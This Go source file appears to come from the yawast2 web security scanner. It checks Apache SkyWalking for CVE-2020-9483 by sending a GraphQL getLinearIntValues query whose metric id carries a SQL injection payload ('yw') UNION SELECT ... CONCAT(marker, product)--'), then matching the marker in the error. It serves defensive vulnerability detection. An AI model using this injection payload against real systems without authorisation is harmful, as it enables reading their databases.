package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(SkyWalkingSQLi{}) }

const ruleSkyWalkingSQLi = "app.skywalking.cve-2020-9483"

// SkyWalkingSQLi checks Apache SkyWalking for CVE-2020-9483 (6.0.0 to 6.6.0
// and 7.0.0, on H2, MySQL or TiDB storage): the metrics queries of its
// GraphQL API put the metric's id in their SQL as given, for anyone who can
// reach the API (the UI's /graphql passes it on, without credentials): the
// storage's database, read.
//
// On a /graphql that answers SkyWalking's getTimeInfo, it asks
// getLinearIntValues for service_cpm over a minute, with an id that closes
// the SQL's string and adds a UNION row whose value is a random marker and
// a product: H2's conversion error naming the marker and the product means
// the SQL ran it. Validated on 6.5.0, 7.0.0 (found) and 8.3.0, 8.4.0 (the
// query's id is gone) in test/labs/skywalking-sqli.
type SkyWalkingSQLi struct{}

func (SkyWalkingSQLi) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.skywalking-sqli",
		Name: "SkyWalking GraphQL metrics query SQL injection (CVE-2020-9483)",
		Description: "On SkyWalking's GraphQL API, asks getLinearIntValues with a metric id that adds a UNION row " +
			"computing a marker and a product: both in the database's error mean the id is put in the SQL. It only " +
			"reads.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "skywalking", "java", "sqli"},
		Rules:         []string{ruleSkyWalkingSQLi},
	}
}

func (SkyWalkingSQLi) Run(ctx context.Context, env *engine.Env) error {
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/graphql"}).String()
	gql := func(query string) (*http.Request, error) {
		body, _ := json.Marshal(map[string]string{"query": query})
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(body))
		if err == nil {
			req.Header.Set("Content-Type", "application/json")
		}
		return req, err
	}
	req, err := gql("{getTimeInfo{timezone}}")
	if err != nil {
		return nil
	}
	info, err := env.HTTP.Do(req)
	if err != nil || info.Response.StatusCode != http.StatusOK || !bytes.Contains(info.Body, []byte(`"getTimeInfo"`)) {
		return nil
	}
	marker := "yw" + strings.ToLower(inject.Letters(8))
	a, b := airflowFactor(), airflowFactor()
	id := fmt.Sprintf("yw') UNION SELECT 'yw',CONCAT('%s',%d*%d)--", marker, a, b)
	query := fmt.Sprintf(`query{getLinearIntValues(metric:{name:"service_cpm",id:%s},`+
		`duration:{start:"2020-04-01 0000",end:"2020-04-01 0001",step:MINUTE}){values{id value}}}`, strconv.Quote(id))
	if req, err = gql(query); err != nil {
		return nil
	}
	ex, err := env.HTTP.Do(req)
	want := marker + strconv.FormatInt(a*b, 10)
	if err != nil || !bytes.Contains(ex.Body, []byte(want)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = query
	ev.Highlight = want
	ev.Data = map[string]string{"shown": "the metric id closed the SQL's string and added a UNION row: the database's " +
		"error named the value it computed (the marker and the product of " + strconv.FormatInt(a, 10) + " and " +
		strconv.FormatInt(b, 10) + ")"}
	env.Emit(finding.Finding{RuleID: ruleSkyWalkingSQLi, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "getLinearIntValues.metric.id",
			ParameterIn: "body"},
		Evidence: ev})
	return nil
}
